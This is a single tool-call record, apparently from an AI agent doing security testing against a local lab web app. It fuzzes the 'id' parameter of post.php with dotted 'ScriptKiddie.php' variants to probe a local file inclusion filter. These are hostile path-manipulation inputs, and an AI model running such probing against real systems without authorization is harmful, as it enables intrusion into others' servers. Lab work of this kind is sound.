# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":300,"max-requests":6,"regexp-match":"Script Kiddie|Post not found","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["....ScriptKiddie.php","..ScriptKiddie.php","...ScriptKiddie.php","xx..xxScriptKiddie.php","ScriptKiddie.php","ScriptKid..die.php"]}},"identifier":"lfi_discriminate_strip_dots_vs_basename"}
```

